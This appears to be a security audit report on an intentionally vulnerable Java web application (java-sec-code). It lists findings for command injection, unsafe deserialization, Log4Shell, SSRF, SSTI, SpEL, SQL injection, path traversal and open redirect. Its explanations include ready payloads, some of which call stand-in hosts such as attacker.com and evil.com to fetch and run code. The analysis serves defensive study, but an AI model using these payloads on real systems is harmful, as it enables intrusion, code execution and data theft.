
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI endpoint exposed to deserialization attacks
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exposes a Java RMI registry on port 1099 (bound on all network interfaces) with no authentication or transport-level protection. Any network-reachable attacker can connect to the RMI registry and remote object endpoints and submit malicious serialized Java objects. RMI endpoints are a well-known vector for remote code execution via Java deserialization attacks (e.g., ysoserial-style gadget chains, historically exploited against JMX/RMI registries). Unless a restrictive deserialization filter (`ObjectInputFilter`, JEP 290) is installed — which this code does not do — an attacker who can reach port 1099 may achieve arbitrary code execution on the server. Additionally, no `java.security.manager` or codebase restrictions are configured, and the registry accepts remote requests from any host. Impact: remote code execution or denial of service on the server host by any client with network access to port 1099.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The user-controlled `filepath` request parameter is concatenated directly into a command string executed by `sh -c`. Even though `ProcessBuilder` is used, the third element is interpreted by a shell, so shell metacharacters are honored. An attacker sends `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `` `id` ``, `$(...)`, `| cmd`, `&& cmd`) to execute arbitrary operating-system commands on the server. The command output is even returned in the HTTP response, giving the attacker direct read access to results. Full remote code execution / server compromise.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The attacker-supplied HTTP `Host` header is concatenated unsanitized into a shell command. Because the command runs under `sh -c`, a request such as:
```
GET /codeinject/host HTTP/1.1
Host: hacked by joychou;cat /etc/passwd
```
causes `sh -c "curl hacked by joychou;cat /etc/passwd"` to be executed. Arbitrary command execution with the privileges of the application; output is returned to the attacker in the response body.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: arbitrary Origin reflection with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-30`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The endpoint copies the attacker-controlled `Origin` request header verbatim into the `Access-Control-Allow-Origin` response header while also enabling `Access-Control-Allow-Credentials: true`. Any attacker-controlled website can therefore make an authenticated victim's browser issue a cross-origin request (with cookies attached via `withCredentials`) to `/cors/vuln/origin` and read the response (the user's name/phone JSON), fully defeating the same-origin policy for this endpoint. Exploitation requires only luring a logged-in user to an attacker page.

### [MEDIUM] CORS wildcard origin exposes sensitive data to any site
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns personal information (`{"name": "JoyChou", "phone": "18200001111"}`) with `Access-Control-Allow-Origin: *`, making it readable via JavaScript from any origin on the internet. Because credentials are not simultaneously allowed, cookie-authenticated requests cannot be read, but any non-cookie-protected data (or data reachable with attacker-known tokens) is exposed to arbitrary cross-origin reads.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint base64-decodes the attacker-supplied `rememberMe` cookie and passes it directly to a native `ObjectInputStream.readObject()` with no class filtering. An attacker can generate a gadget-chain payload (e.g., ysoserial `CommonsCollections5`, as the code's own comment demonstrates) that triggers arbitrary command execution when deserialized. Since the endpoint is unauthenticated, any attacker with network access achieves unauthenticated Remote Code Execution on the server.

### [CRITICAL] Jackson polymorphic deserialization via enabled default typing leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/deserialize/jackson` endpoint deserializes a fully attacker-controlled request parameter with `ObjectMapper.enableDefaultTyping()` and a target type of `Object`. Default typing embeds `@class`/`["class", {...}]` type information in the JSON, so an attacker can instantiate arbitrary classes on the classpath and invoke setters with controlled values. This is the classic Jackson polymorphic-typing deserialization gadget (e.g., `JndiRealmFactory` / `JdbcRowSetImpl` leading to JNDI injection and RCE — the commented payload at line 87 is exactly such an exploit). Unauthenticated remote code execution results.

### [MEDIUM] Deserialization filter relies solely on a class blacklist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-693
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/security` endpoint still deserializes unauthenticated, attacker-controlled cookie data, protecting itself only with a blacklist-based `ObjectInputStream` subclass. Blacklist-based deserialization filters are routinely bypassed: any gadget class not present on the list (including gadgets in the application's own classes or other dependencies) remains exploitable. A denylist must be replaced with a strict allowlist of expected classes (or, better, the data should not be deserialized from user input at all), otherwise the endpoint remains one unknown gadget away from RCE.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    // ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes fully attacker-controlled POST body directly to `JSON.parseObject()`. With a vulnerable fastjson version (autoType enabled, e.g., ≤ 1.2.47 bypass range or ≤ 1.2.24 default), an attacker can supply a `@type` payload to instantiate arbitrary classes. A classic exploitation path that does **not** require `Feature.SupportNonPublicField` is the JNDI injection gadget:

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com/Exploit","autoCommit":true}
```

This triggers a JNDI lookup against an attacker-controlled LDAP/RMI server, loading a malicious class and achieving unauthenticated remote code execution on the server. The `main` method in the same file (lines 30–34) explicitly demonstrates the TemplatesImpl RCE gadget with `Feature.SupportNonPublicField`, confirming the intended vulnerable configuration of the fastjson dependency. Impact: full server compromise.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Arbitrary File Write via Path Traversal in `/file/upload`
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The uploaded file's name is taken verbatim from the multipart request (`file.getOriginalFilename()`) and concatenated to `/tmp/` without any sanitization. An attacker crafting a raw multipart request can set the filename to `../../etc/cron.d/pwn` (or on Windows `..\\..\\webapps\\app\\shell.jsp`) and have arbitrary file content written to any location the application user can access. This can lead to remote code execution (e.g., overwriting cron jobs, SSH keys, application configuration, or dropping a webshell into a served directory). There is no authentication check, filename validation, extension whitelist, or content check in this endpoint at all.

### [HIGH] Path Traversal in `/file/upload/picture` Bypasses Upload Directory via Filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:92-144`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
String filePath = UPLOADED_FOLDER + fileName;
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although this endpoint validates the file suffix, MIME type, and image content, it never sanitizes the filename itself. A filename such as `../../../var/www/html/avatar.jpg` passes the suffix whitelist (`.jpg`), can carry a genuine image's magic bytes to pass `ImageIO.read`, and is then written outside `/tmp/` via `Files.write`. An attacker can overwrite existing image files anywhere on the filesystem reachable by the app user (e.g., replacing a served image with a malicious one, overwriting application assets), and the same traversal path is used in the `convert()` temp file (`randomFilePath`), so the attacker-controlled traversal name also lands in the delete/cleanup logic.

### [LOW] Predictable Cleanup and Race Condition on Static Temp File Path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36-132`
- **CWE**: CWE-367 (Time-of-check Time-of-use / CWE-546 Suspicious Static Field)
- **Evidence**:
```java
private static String randomFilePath = "";
...
boolean isImageFlag = isImage(excelFile);
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a shared static field written in `convert()` and later used for deletion. Under concurrent uploads, one request can delete another request's temp file, or leave its own temp file orphaned. Additionally, when the suffix whitelist check fails (line 105), `deleteFile(filePath)` is called but the temp file created by `convert()` (which runs before the checks, line 93) is never removed, leaving attacker-controlled content with an attacker-chosen extension in `/tmp/`. This weakens the intended containment of rejected uploads.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] Sensitive JWT cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries a JWT authentication token but is created without `cookie.setHttpOnly(true)`. The cookie is therefore readable by client-side JavaScript, so any XSS vulnerability elsewhere in the application (or in injected third-party scripts) allows an attacker to exfiltrate the session token and impersonate the user for up to 24 hours (the cookie's max age). Setting `HttpOnly` is the standard mitigation for session-bearing cookies.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — JNDI lookup injection via user-controlled log message (Log4j RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The unsanitized, attacker-controlled `token` request parameter is passed directly to the Log4j 2 logger. If a vulnerable Log4j 2 version (< 2.15.0, e.g. 2.x prior to the Log4Shell fixes) is on the classpath and message lookup is enabled (default for affected versions), an attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/evil}`. Log4j performs the JNDI lookup during message formatting, fetching and loading the remote class from the attacker-controlled LDAP/RMI server, resulting in unauthenticated remote code execution on the application server. The code comment itself references the `${jndi:ldap://...}` payload, confirming the intended vulnerable configuration. Impact is full server compromise. Remediation: upgrade Log4j to ≥ 2.17.1 (or apply vendor mitigations such as setting `log4j2.formatMsgNoLookups=true` / removing the JndiLookup class), and never log raw user input without validation.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Arbitrary File Read via Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(...)`/`Files.readAllBytes()` with no validation, sanitization, or path canonicalization check. An attacker can supply an absolute path (e.g., `?filepath=/etc/passwd`) or a relative traversal sequence (e.g., `?filepath=../../../../../etc/passwd`, as noted in the code's own comment) to read any file readable by the application user. The file contents are returned base64-encoded in the HTTP response, giving the attacker direct exfiltration of arbitrary files — including configuration files, source code, private keys, and credentials (e.g., `application.properties`, `/proc/self/environ`). This is an unauthenticated arbitrary file read leading to full compromise of sensitive data on the host.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-95 (Eval Injection / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/qlexpress/vuln1` endpoint takes the raw HTTP request body and executes it directly as a QLExpress script with no sandboxing (`ExpressRunner` is created with default configuration and no `QLExpressRunStrategy` restrictions are applied). QLExpress is a full scripting language that can instantiate arbitrary Java classes, so an attacker can achieve unauthenticated remote code execution by sending a payload in the request body, e.g. the one hinted at in the code's own comment:

```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Exploit').newInstance();
```

or by directly invoking `java.lang.Runtime.getRuntime().exec("...")`. Impact is complete server compromise: arbitrary command execution, file read/write, and lateral movement within the network.

Note: the `/qlexpress/sec` endpoint at line 36-38 applies the intended mitigation (`setForbidInvokeSecurityRiskMethods(true)` plus a method whitelist), so it is not reported.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()` without any validation or allowlist. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any arbitrary command, e.g. `cmd=curl%20http://evil.sh%20|%20sh`) and the command is executed with the privileges of the application server. The command output is even returned in the HTTP response, giving the attacker full interactive command execution and data exfiltration.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The attacker-controlled `cmd` parameter is passed as the command string to `/bin/sh -c`, so shell metacharacters are fully interpreted. A request such as `GET /rce/ProcessBuilder?cmd=cat%20/etc/passwd` executes arbitrary shell commands on the host. Although the array form of ProcessBuilder is used, wrapping the input in `sh -c` completely defeats that mitigation.

### [CRITICAL] Remote Code Execution via ScriptEngine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is interpolated into a Nashorn `load()` call and evaluated. An attacker hosts a JavaScript file containing e.g. `var x = java.lang.Runtime.getRuntime().exec("whoami");` and sends `GET /rce/jscmd?jsurl=http://attacker.com/evil.js`. Nashorn's `load()` fetches and executes the remote script with full Java access, resulting in arbitrary code execution on the server. Additionally, the string interpolation allows breaking out of the quoted string to inject arbitrary JS expressions.

### [CRITICAL] Unsafe YAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` without `SafeConstructor` allows arbitrary class instantiation through YAML tags. An attacker sends a payload such as `GET /rce/vuln/yarm?content=!!javax.script.ScriptEngineManager%20[!!java.net.URLClassLoader%20[[!!java.net.URL%20[%22http://attacker.com/payload.jar%22]]]]`, causing the server to instantiate `javax.script.ScriptEngineManager` with an attacker-supplied `URLClassLoader`. The constructor of the loaded class executes arbitrary code (classic yaml-payload gadget), yielding full RCE.

### [CRITICAL] Arbitrary Code Execution via GroovyShell Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` request parameter is compiled and executed as Groovy code. A request such as `GET /rce/groovy?content="whoami".execute()` (or `"cat /etc/passwd".execute().text`) executes arbitrary code with the application's privileges, resulting in full server compromise.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL query and executed with a plain `Statement`. An attacker can send `?username=' OR '1'='1` to dump all user rows (including password hashes returned in the response), or use `'; <payload>--` for stacked/injected queries depending on driver configuration. The result is returned to the caller, making it an exploitable data-exfiltration endpoint.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The query is built by concatenating user input *before* being passed to `prepareStatement`, with no `?` placeholder and no `setString` binding. This provides no protection — the input is parsed as part of the SQL statement. The same payloads as the `/sqli/jdbc/vuln` endpoint (`?username=' OR '1'='1`) bypass the query logic and leak all user credentials.

### [HIGH] SQL Injection through MyBatis `${}` mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` request parameter is passed to a mapper whose documented generated SQL is `select * from users where username = 'joychou' or '1'='1'`, i.e. the value is interpolated via MyBatis `${}` instead of `#{}` parameter binding. An attacker controls the injected SQL, enabling authentication-bypass-style tautology attacks and full row dumping of the `users` table through the returned `List<User>`.

### [HIGH] SQL Injection through MyBatis `${}` mapper in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The parameter is interpolated into a `LIKE '%...%'` clause using `${}` (documented as `where username like '%joychou' or '1'='1%'`). Because the value is concatenated into the SQL text, an attacker can close the LIKE literal and append arbitrary SQL (e.g., `?username=%' OR '1'='1`), extracting all user records including passwords.

### [HIGH] SQL Injection in ORDER BY clause via MyBatis `${}` (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is interpolated into an `ORDER BY` clause via `${}` (documented as `select * from users order by id desc-- asc`). Since `ORDER BY` cannot be parameterized, this is a common injection sink: an attacker can append arbitrary SQL after the clause (e.g., `?sort=id;DROP TABLE users--` depending on driver support, or use error/boolean-based techniques) and manipulate or destroy query results.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] SSRF via arbitrary URL in `/ssrf/urlConnection/vuln` (supports `file://`, `ftp://`, `jar://` protocols)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `HttpUtils.URLConnection()` with no protocol or host validation. Since `URLConnection` supports `file`, `ftp`, `jar`, `netdoc` and other protocols, an attacker can read arbitrary local files (`?url=file:///etc/passwd`), access internal network services (cloud metadata endpoints like `http://169.254.169.254`, internal admin panels), and scan internal ports. The response body is returned to the attacker, making this a fully readable SSRF.

### [HIGH] SSRF / arbitrary local file read in `/ssrf/openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: The attacker-controlled `url` is passed to `new URL(url).openStream()` with no validation, and the fetched content is streamed back in the HTTP response. An attacker can exfiltrate local files (`?url=file:///etc/passwd`), read internal-only HTTP services, or reach cloud metadata endpoints. Additionally, the `content-disposition` header value is built from the raw URL (`WebUtils.getNameWithoutExtension(url)`), allowing response header injection if the filename segment contains CRLF characters.

### [HIGH] SSRF via `HttpURLConnection` in `/ssrf/HttpURLConnection/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-controlled `url` is fetched with `HttpURLConnection` without any allow-list or protocol check, and redirects are followed by default. An attacker can probe and interact with internal services (including cloud metadata at `169.254.169.254`) and read the response, or bypass naive network controls via redirects to `file://`-capable flows.

### [HIGH] SSRF via Apache HttpAsyncClient in `/ssrf/HttpSyncClients/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The raw user-supplied URL is requested server-side with no validation. An attacker can make the server issue arbitrary HTTP(S) requests to internal hosts, enabling internal network scanning, interaction with internal-only services, and retrieval of sensitive responses (e.g., cloud instance credentials from the metadata service).

### [HIGH] SSRF via RestTemplate in `/ssrf/restTemplate/vuln2`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Unlike `vuln1` (which uses `RequestHttpBanRedirects`), this endpoint uses `httpService.RequestHttp`, which does not restrict redirects or validate the destination. The fully attacker-controlled `url` is requested server-side and the body is returned, allowing internal service access, metadata service credential theft, and internal port scanning.

### [HIGH] SSRF via Hutool `HttpUtil.get` in `/ssrf/hutool/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The user-supplied `url` is fetched directly with Hutool's `HttpUtil.get` with no protocol, host, or IP validation, and the response body is returned to the attacker. This allows requests to arbitrary internal endpoints, including the cloud metadata service, and full response disclosure.

### [MEDIUM] SSRF DNS rebinding bypass in `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint performs a check-then-use (TOCTOU) validation: `checkSSRFWithoutRedirect` resolves the hostname and validates the resolved IP, but `HttpUtil.get(url)` then performs a second, independent DNS resolution of the same hostname. Explicitly setting the DNS cache TTL to 0 guarantees the second lookup re-resolves. An attacker controlling a DNS server can return a safe public IP during validation and an internal IP (e.g., `169.254.169.254` or an internal service) during the actual request, bypassing the SSRF protection and reading the internal response. Note also that `Security.setProperty` mutates JVM-global DNS caching behavior for the whole application.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly as the template source to `Velocity.evaluate()`. Velocity templates are executable by design: an attacker can inject template directives such as `#set($e="e");$e.getClass().forName("java.lang.Runtime")...` to invoke arbitrary Java methods via reflection, achieving unauthenticated remote code execution on the server (e.g., spawning processes, reading/writing files, exfiltrating data). The endpoint is publicly mapped via `@GetMapping("/ssti/velocity")` with no authentication or input validation, so any attacker who can reach the endpoint can execute arbitrary commands. The fix, as noted in the code comment, is to never pass user-controlled input as a template — render fixed templates and only pass user data as context variables.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via unvalidated user input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The raw user-supplied request parameter `value` is parsed and evaluated as a SpEL expression using `SpelExpressionParser` with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker sends a request such as `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("curl http://evil.com/shell.sh -o /tmp/s.sh")` to execute arbitrary operating-system commands on the server, resulting in full remote code execution. Alternatively `T(java.lang.ProcessBuilder)` can be used to spawn processes.

### [CRITICAL] SpEL Template Injection via unvalidated user input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: The user-controlled `value` parameter is parsed as a SpEL template and evaluated against a `StandardEvaluationContext`. Because the template context evaluates everything inside `#{ ... }` with full SpEL power (type references, constructors, method calls), an attacker submits `?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` (or any other payload) to execute arbitrary commands on the host, achieving unauthenticated remote code execution. The explicit use of `StandardEvaluationContext` provides no restriction whatsoever, unlike `SimpleEvaluationContext`.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring "redirect:" prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly to the Spring `"redirect:"` view name with no validation. A request such as `/urlRedirect/redirect?url=https://evil.example.com` makes Spring issue a redirect to the attacker-controlled site. An attacker can abuse this in phishing campaigns (e.g., `https://trusted-app.com/urlRedirect/redirect?url=https://evil.example.com/phish`), making the link appear to originate from the trusted domain, and can also steal OAuth tokens/authorization codes passed as query parameters.

### [HIGH] Open Redirect via Attacker-Controlled Location Header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The `url` request parameter is written verbatim into the `Location` response header. Any absolute URL supplied by the attacker is honored by the browser, e.g. `/urlRedirect/setHeader?url=https://evil.example.com` returns a 301 to the attacker's site. Because the status is a permanent 301, browsers and intermediaries may cache the malicious redirect, amplifying the impact. No whitelist or scheme check is performed.

### [HIGH] Open Redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The user-controlled `url` parameter is passed directly to `HttpServletResponse.sendRedirect()`, which performs no restriction on the target. A request like `/urlRedirect/sendRedirect?url=//evil.example.com` or `?url=https://evil.example.com` redirects the victim to an attacker-controlled host. This enables phishing via a trusted domain and can be used to exfiltrate sensitive URL parameters (tokens, session identifiers) from referrers or redirect chains.

